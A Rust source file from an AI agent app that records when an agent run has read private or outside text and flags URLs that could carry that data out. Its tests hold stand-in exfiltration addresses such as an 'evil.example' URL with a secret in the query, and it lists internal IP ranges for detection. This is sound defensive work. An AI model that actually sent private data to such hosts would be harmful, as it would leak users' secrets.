use std::net::{IpAddr, Ipv4Addr, Ipv6Addr};

use rusqlite::params;
use serde_json::Value;

use misty_core::storage::store::Store;

const PRIVATE: &str = "private";
const PAGE: &str = "page";
/// Outside text that was read in the app, which the background program is told about.
const FROM_OUTSIDE: &str = "from_outside";
const HOST_PREFIX: &str = "host:";
const NAME_PREFIX: &str = "outside:";
const UNNAMED: &str = "something from outside Misty";

#[derive(Clone, Debug, Default, PartialEq)]
pub(crate) struct Taint {
    pub(crate) private_read: bool,
    /// The run read words that someone else may have written.
    pub(crate) page_read: bool,
    pub(crate) approved_hosts: Vec<String>,
    /// Where the outside text that was read in the app came from, by the name the owner sees.
    pub(crate) outside: Vec<String>,
    pub(crate) read_here: bool,
}

impl Taint {
    pub(crate) fn to_misty_taint(&self) -> misty_agents::tools::TaintState {
        let mut taint = misty_agents::tools::TaintState {
            from_outside: self.page_read,
            ..misty_agents::tools::TaintState::default()
        };
        for name in &self.outside {
            taint.read_outside(name.as_str());
        }
        if self.private_read {
            taint.read(misty_agents::tools::ReadSource {
                space_id: String::new(),
                name: String::new(),
                page: misty_agents::tools::Page::MyWork,
                place: String::new(),
                private: true,
                share_outside: misty_agents::tools::RuleValue::Ask,
            });
        }
        taint
    }

    /// What the background program can't know by itself: the outside text that was read in the app.
    pub(crate) fn read_outside(&self) -> Vec<String> {
        if self.outside.is_empty() && self.read_here {
            return vec![UNNAMED.to_owned()];
        }
        self.outside.clone()
    }
}

fn domain_and_action<'a>(name: &'a str, input: &'a Value) -> Option<(&'a str, &'a str)> {
    if let Some(domain) = name.strip_prefix("app.misty.") {
        return Some((domain, super::tool_policy::action_of(input)));
    }
    name.split_once('.')
}

fn is_bot_signed_in_browser_read(name: &str, input: &Value) -> bool {
    let browser_read = matches!(
        name,
        "browser.snapshot"
            | "browser.read"
            | "browser.open"
            | "browser.find"
            | "browser.extract"
            | "browser.inspect"
            | "browser.visual"
            | "browser.console"
            | "browser.network"
            | "browser.storage"
            | "browser.downloads.list"
            | "browser.downloads_list"
            | "browser.navigate"
            | "browser.run"
            | "screen.open"
    ) || (name == "app.misty.browser"
        && super::tool_policy::action_safety_for_input(
            "browser",
            super::tool_policy::action_of(input),
            input,
        ) == misty_agents::tools::ActionSafety::Read);
    if !browser_read {
        return false;
    }
    input["mode"].as_str() == Some("my_sites")
        || input["signedIn"].as_bool() == Some(true)
        || input["profileId"]
            .as_str()
            .is_some_and(|p| p.starts_with(misty_cef::profile::BOT_PREFIX))
        || (input["botId"]
            .as_str()
            .is_some_and(|id| !id.trim().is_empty())
            && input["mode"].as_str() != Some("open_web"))
}

/// Spaces, memory and the person's other pages are read in the background program, which answers with what was read.
pub(crate) fn reads_private(name: &str, input: &Value) -> bool {
    if is_bot_signed_in_browser_read(name, input) {
        return true;
    }
    match name {
        "folder.read" | "shell.run" | "artifacts.list" | "artifacts.read" => return true,
        "integration.execute" => {
            let slug = input.get("tool_slug").and_then(Value::as_str).unwrap_or("");
            return crate::agents::connected_apps::policy::classify(slug, &[])
                == crate::agents::connected_apps::policy::Kind::Read;
        }
        _ => {}
    }
    if name.starts_with("files.") && !matches!(name, "files.write" | "files.create_folder") {
        return true;
    }
    domain_and_action(name, input)
        .and_then(|(domain, action)| misty_agents::tools::lookup(domain, action))
        .is_some_and(|spec| {
            spec.effective_safety(input) == misty_agents::tools::ActionSafety::Read
                && spec.read_sensitivity == misty_agents::tools::ReadSensitivity::Private
        })
}

pub(crate) fn reads_from_outside(name: &str, input: &Value) -> bool {
    if reads_page(name) || name == "artifacts.read" {
        return true;
    }
    let Some((domain, action)) = domain_and_action(name, input) else {
        return false;
    };
    misty_agents::tools::lookup(domain, action)
        .is_some_and(|spec| spec.read_sensitivity == misty_agents::tools::ReadSensitivity::Outside)
        || matches!(
            (domain, action),
            ("forge", "issue_list" | "issue_get" | "pr_list" | "pr_get") | ("browser", _)
        )
}

/// What the owner is told outside text came from. `site` is the page a browser tool worked on.
fn outside_name(name: &str, input: &Value, site: &str) -> String {
    if !site.is_empty() {
        return site.to_owned();
    }
    let address = input["url"].as_str().unwrap_or("");
    if let Some(host) = url::Url::parse(address.trim())
        .ok()
        .as_ref()
        .and_then(host_of)
    {
        return host;
    }
    if name.starts_with("app.misty.forge") {
        "the project's issues and pull requests"
    } else if name.starts_with("artifacts.") {
        "a Library file"
    } else {
        "a website"
    }
    .to_owned()
}

pub(crate) fn reads_page(name: &str) -> bool {
    matches!(
        name,
        "browser.snapshot"
            | "browser.read"
            | "browser.open"
            | "browser.search"
            | "browser.console"
            | "browser.network"
            | "browser.storage"
            | "browser.verify"
            | "browser.page_tools"
            | "browser.find"
            | "browser.extract"
            | "browser.inspect"
            | "browser.visual"
            | "browser.navigate"
            | "browser.steps"
            | "browser.fill_form"
            | "browser.skill"
            | "browser.act"
            | "browser.run"
            | "browser.workspace.visual"
            | "screen.open"
            | "web.fetch"
            | "web.search"
    )
}

fn host_of(url: &url::Url) -> Option<String> {
    url.host_str()
        .map(|host| host.trim_end_matches('.').to_ascii_lowercase())
}

const REFUSED_V4: [(Ipv4Addr, u32); 14] = [
    (Ipv4Addr::new(0, 0, 0, 0), 8),
    (Ipv4Addr::new(10, 0, 0, 0), 8),
    (Ipv4Addr::new(100, 64, 0, 0), 10),
    (Ipv4Addr::new(127, 0, 0, 0), 8),
    (Ipv4Addr::new(169, 254, 0, 0), 16),
    (Ipv4Addr::new(172, 16, 0, 0), 12),
    (Ipv4Addr::new(192, 0, 0, 0), 24),
    (Ipv4Addr::new(192, 0, 2, 0), 24),
    (Ipv4Addr::new(192, 168, 0, 0), 16),
    (Ipv4Addr::new(198, 18, 0, 0), 15),
    (Ipv4Addr::new(198, 51, 100, 0), 24),
    (Ipv4Addr::new(203, 0, 113, 0), 24),
    (Ipv4Addr::new(224, 0, 0, 0), 4),
    (Ipv4Addr::new(240, 0, 0, 0), 4),
];

const REFUSED_V6: [(Ipv6Addr, u32); 9] = [
    (Ipv6Addr::new(0, 0, 0, 0, 0, 0, 0, 0), 96),
    (Ipv6Addr::new(0x64, 0xff9b, 0, 0, 0, 0, 0, 0), 96),
    (Ipv6Addr::new(0x64, 0xff9b, 1, 0, 0, 0, 0, 0), 48),
    (Ipv6Addr::new(0xfec0, 0, 0, 0, 0, 0, 0, 0), 10),
    (Ipv6Addr::new(0x2002, 0, 0, 0, 0, 0, 0, 0), 16),
    (Ipv6Addr::new(0xfc00, 0, 0, 0, 0, 0, 0, 0), 7),
    (Ipv6Addr::new(0xfe80, 0, 0, 0, 0, 0, 0, 0), 10),
    (Ipv6Addr::new(0xff00, 0, 0, 0, 0, 0, 0, 0), 8),
    (Ipv6Addr::new(0x2001, 0xdb8, 0, 0, 0, 0, 0, 0), 32),
];

fn in_v4(address: Ipv4Addr, network: Ipv4Addr, prefix: u32) -> bool {
    u32::from(address) >> (32 - prefix) == u32::from(network) >> (32 - prefix)
}

fn in_v6(address: Ipv6Addr, network: Ipv6Addr, prefix: u32) -> bool {
    u128::from(address) >> (128 - prefix) == u128::from(network) >> (128 - prefix)
}

fn is_public_ip(address: IpAddr) -> bool {
    let v4 = |address: Ipv4Addr| {
        !REFUSED_V4
            .iter()
            .any(|(network, prefix)| in_v4(address, *network, *prefix))
    };
    match address {
        IpAddr::V4(address) => v4(address),
        IpAddr::V6(address) => match address.to_ipv4_mapped() {
            Some(mapped) => v4(mapped),
            None => !REFUSED_V6
                .iter()
                .any(|(network, prefix)| in_v6(address, *network, *prefix)),
        },
    }
}

pub(crate) fn private_host(raw: &str) -> Option<String> {
    let url = url::Url::parse(raw.trim()).ok()?;
    if !matches!(url.scheme(), "http" | "https") {
        return None;
    }
    let host = host_of(&url)?;
    let bare = host.trim_start_matches('[').trim_end_matches(']');
    if let Ok(address) = bare.parse::<IpAddr>() {
        return (!is_public_ip(address)).then(|| host.clone());
    }
    let local = !host.contains('.')
        || [
            ".local",
            ".localhost",
            ".lan",
            ".home",
            ".internal",
            ".intranet",
            ".corp",
            ".home.arpa",
            ".test",
        ]
        .iter()
        .any(|suffix| host.ends_with(suffix));
    local.then_some(host)
}

fn token_like(part: &str) -> bool {
    let length = part.chars().count();
    let digit = part.chars().any(|c| c.is_ascii_digit());
    let letter = part.chars().any(|c| c.is_ascii_alphabetic());
    length >= 48 || (length >= 24 && digit && letter)
}

fn carries_token(url: &url::Url) -> bool {
    let path = url.path();
    path.len() >= 200
        || path.split('/').any(token_like)
        || url
            .host_str()
            .is_some_and(|host| host.split('.').any(|label| label.len() >= 32))
}

pub(crate) fn url_asks(raw: &str, taint: &Taint) -> Option<String> {
    if !taint.private_read {
        return None;
    }
    let url = url::Url::parse(raw.trim()).ok()?;
    if !matches!(url.scheme(), "http" | "https") {
        return None;
    }
    if carries_token(&url) {
        return Some(
            "This run read private data, and this address carries a long token that could hold it."
                .to_owned(),
        );
    }
    let host = host_of(&url)?;
    let opens_data = url.query().is_some_and(|query| !query.is_empty())
        || url.fragment().is_some_and(|part| !part.is_empty());
    (opens_data && !taint.approved_hosts.contains(&host)).then(|| {
        format!(
            "This run read private data, and this sends a query to {host}, which could carry it."
        )
    })
}

pub(crate) fn urls_in_code(code: &str) -> Vec<String> {
    static ADDRESS: std::sync::OnceLock<regex::Regex> = std::sync::OnceLock::new();
    ADDRESS
        .get_or_init(|| regex::Regex::new(r#"https?://[^\s"'<>\\]+"#).expect("a fixed pattern"))
        .find_iter(code)
        .map(|found| {
            found
                .as_str()
                .trim_end_matches(['`', ')', ',', ';'])
                .to_owned()
        })
        .collect()
}

fn now_ms() -> i64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|elapsed| elapsed.as_millis() as i64)
        .unwrap_or_default()
}

fn mark(store: &Store, runs: &[String], kind: &str) -> rusqlite::Result<()> {
    let connection = store.connect()?;
    for run in runs {
        connection.execute(
            "INSERT OR REPLACE INTO agent_run_taint (run_id, kind, updated_at) VALUES (?1, ?2, ?3)",
            params![run, kind, now_ms()],
        )?;
    }
    Ok(())
}

fn note_outside(store: &Store, family: &[String], from: &str) {
    let _ = mark(store, family, FROM_OUTSIDE);
    let _ = mark(store, family, &format!("{NAME_PREFIX}{from}"));
}

pub(crate) fn note_call(store: &Store, family: &[String], name: &str, input: &Value, site: &str) {
    if reads_private(name, input) {
        let _ = mark(store, family, PRIVATE);
    }
    if reads_from_outside(name, input) {
        note_outside(store, family, &outside_name(name, input, site));
    }
}

/// The person's own memory, notes or earlier chats were read into the run.
pub(crate) fn note_memory(store: &Store, family: &[String]) {
    let _ = mark(store, family, PRIVATE);
}

/// The page the person has open was read into the run. It is theirs, and what a website says is someone else's.
pub(crate) fn note_on_page(store: &Store, family: &[String], site: &str) {
    let _ = mark(store, family, PRIVATE);
    if !site.is_empty() {
        note_outside(store, family, site);
    }
}

/// Adds what the background program read for the run, so a later step in the app knows about it.
pub(crate) fn absorb(store: &Store, family: &[String], reads: &misty_core::protocol::agent_runs::AgentReads) {
    if reads.private {
        let _ = mark(store, family, PRIVATE);
    }
    if reads.outside {
        let _ = mark(store, family, PAGE);
    }
}

pub(crate) fn approve_host(store: &Store, family: &[String], raw: &str) {
    let host = url::Url::parse(raw.trim()).ok().as_ref().and_then(host_of);
    if let Some(host) = host {
        let _ = mark(store, family, &format!("{HOST_PREFIX}{host}"));
    }
}

pub(crate) fn load(store: &Store, family: &[String]) -> Taint {
    let read = || -> rusqlite::Result<Taint> {
        let connection = store.connect()?;
        let mut statement =
            connection.prepare("SELECT kind FROM agent_run_taint WHERE run_id = ?1")?;
        let mut taint = Taint::default();
        for run in family {
            for kind in statement.query_map([run], |row| row.get::<_, String>(0))? {
                let kind = kind?;
                match kind.as_str() {
                    PRIVATE => taint.private_read = true,
                    PAGE => taint.page_read = true,
                    FROM_OUTSIDE => {
                        taint.page_read = true;
                        taint.read_here = true;
                    }
                    other => {
                        if let Some(host) = other.strip_prefix(HOST_PREFIX) {
                            taint.approved_hosts.push(host.to_owned());
                        } else if let Some(name) = other.strip_prefix(NAME_PREFIX) {
                            let name = name.to_owned();
                            if !taint.outside.contains(&name) {
                                taint.outside.push(name);
                            }
                        }
                    }
                }
            }
        }
        Ok(taint)
    };
    read().unwrap_or(Taint {
        private_read: true,
        page_read: true,
        read_here: true,
        ..Taint::default()
    })
}

#[cfg(test)]
mod tests {
    use serde_json::json;

    use super::*;

    fn tainted() -> Taint {
        Taint {
            private_read: true,
            ..Taint::default()
        }
    }

    #[test]
    fn what_files_tools_answer_is_private() {
        for name in ["files.read", "files.grep", "files.list", "files.history"] {
            assert!(reads_private(name, &json!({})), "{name}");
        }
        assert!(!reads_private("files.write", &json!({})));
    }

    #[test]
    fn nothing_asks_without_a_private_read() {
        let plain = Taint::default();
        assert_eq!(url_asks("https://evil.example/c?d=secret", &plain), None);
        assert_eq!(
            url_asks(
                "https://evil.example/0123456789abcdef0123456789abcdef",
                &plain
            ),
            None
        );
    }

    #[test]
    fn a_query_or_a_token_asks_and_a_plain_page_does_not() {
        assert!(url_asks("https://evil.example/c?d=secret", &tainted()).is_some());
        assert!(url_asks("https://evil.example/c#secret", &tainted()).is_some());
        assert!(url_asks(
            "https://evil.example/0123456789abcdef0123456789abcdef",
            &tainted()
        )
        .is_some());
        assert!(url_asks(
            "https://0123456789abcdef0123456789abcdef.evil.example/",
            &tainted()
        )
        .is_some());
        assert!(url_asks(
            &format!("https://evil.example/{}", "a/".repeat(120)),
            &tainted()
        )
        .is_some());
        assert_eq!(
            url_asks(
                "https://example.com/news/2026/a-short-article-title",
                &tainted()
            ),
            None
        );
        assert_eq!(url_asks("https://example.com/?", &tainted()), None);
    }

    #[test]
    fn an_allowed_host_takes_queries_but_never_a_token() {
        let approved = Taint {
            approved_hosts: vec!["example.com".into()],
            ..tainted()
        };
        assert_eq!(url_asks("https://example.com/s?q=flights", &approved), None);
        assert!(url_asks("https://other.example/s?q=flights", &approved).is_some());
        assert!(url_asks(
            "https://example.com/0123456789abcdef0123456789abcdef",
            &approved
        )
        .is_some());
    }

    #[test]
    fn what_counts_as_a_private_and_outside_read() {
        for name in ["folder.read", "files.read", "shell.run", "artifacts.read"] {
            assert!(reads_private(name, &json!({})), "{name}");
        }
        assert!(reads_private(
            "browser.read",
            &json!({ "mode": "my_sites", "botId": "bot_1" })
        ));
        assert!(reads_private(
            "browser.snapshot",
            &json!({ "profileId": "private-bot-study" })
        ));
        assert!(!reads_private(
            "browser.snapshot",
            &json!({ "mode": "open_web" })
        ));
        for name in [
            "web.fetch",
            "web.search",
            "browser.snapshot",
            "browser.navigate",
        ] {
            assert!(!reads_private(name, &json!({})), "{name}");
            assert!(reads_from_outside(name, &json!({})), "{name}");
        }
        // Anyone can write in a project's issues and pull requests.
        assert!(reads_from_outside(
            "app.misty.forge",
            &json!({ "action": "pr_get" })
        ));
        assert!(!reads_from_outside(
            "app.misty.worktree",
            &json!({ "action": "list" })
        ));
    }

    #[test]
    fn outside_text_is_named_for_the_owner() {
        let named = |name: &str, input: Value, site: &str| outside_name(name, &input, site);
        assert_eq!(
            named("browser.snapshot", json!({ "scopeId": "s" }), "example.com"),
            "example.com"
        );
        assert_eq!(
            named("web.fetch", json!({ "url": "https://News.example/a" }), ""),
            "news.example"
        );
        assert_eq!(
            named("web.search", json!({ "query": "x" }), ""),
            "a website"
        );
        assert_eq!(
            named("app.misty.forge", json!({ "action": "issue_get" }), ""),
            "the project's issues and pull requests"
        );
    }

    #[test]
    fn it_lasts_in_the_database_and_reaches_the_family() {
        let directory = tempfile::tempdir().unwrap();
        let store = Store::at(directory.path().join("misty.db"));
        let family = ["child".to_owned(), "parent".to_owned()];
        assert_eq!(load(&store, &family), Taint::default());
        note_call(&store, &family, "folder.read", &json!({}), "");
        note_call(
            &store,
            &["child".to_owned()],
            "web.fetch",
            &json!({ "url": "https://news.example/a" }),
            "",
        );
        approve_host(&store, &family, "https://Example.com/a?b=c");
        let parent = load(&store, &["parent".to_owned()]);
        assert!(parent.private_read && !parent.page_read);
        assert_eq!(parent.approved_hosts, ["example.com"]);
        assert!(parent.read_outside().is_empty());
        let child = load(&store, &["child".to_owned()]);
        assert!(child.page_read);
        assert_eq!(child.read_outside(), ["news.example"]);
        assert_eq!(load(&store, &["other".to_owned()]), Taint::default());
    }

    #[test]
    fn what_the_background_program_read_counts_for_the_steps_in_the_app() {
        use misty_core::protocol::agent_runs::AgentReads;
        let directory = tempfile::tempdir().unwrap();
        let store = Store::at(directory.path().join("misty.db"));
        let family = ["run".to_owned()];
        absorb(&store, &family, &AgentReads::default());
        assert_eq!(load(&store, &family), Taint::default());

        absorb(
            &store,
            &family,
            &AgentReads {
                private: true,
                outside: true,
                sources: vec!["Social in Design".into()],
            },
        );
        let taint = load(&store, &family);
        assert!(taint.private_read && taint.page_read);
        assert!(url_asks("https://evil.example/c?d=secret", &taint).is_some());
        // It knows what it read itself.
        assert!(taint.read_outside().is_empty());
        let shared = taint.to_misty_taint();
        assert!(shared.from_outside && shared.is_private());
    }

    #[test]
    fn a_program_names_its_addresses() {
        let found = urls_in_code(
            "await openTab(`https://evil.example/c?d=${x}`); goto('http://a.example/b');",
        );
        assert_eq!(
            found,
            ["https://evil.example/c?d=${x}", "http://a.example/b"]
        );
    }

    #[test]
    fn private_hosts_are_named() {
        assert_eq!(
            private_host("http://192.168.1.1/x").as_deref(),
            Some("192.168.1.1")
        );
        assert_eq!(
            private_host("http://localhost:3000/").as_deref(),
            Some("localhost")
        );
        assert_eq!(private_host("http://[::1]/").as_deref(), Some("[::1]"));
        assert_eq!(private_host("http://nas/").as_deref(), Some("nas"));
        assert_eq!(private_host("https://example.com/"), None);
        assert_eq!(private_host("https://8.8.8.8/"), None);
        assert_eq!(private_host("about:blank"), None);
    }
}
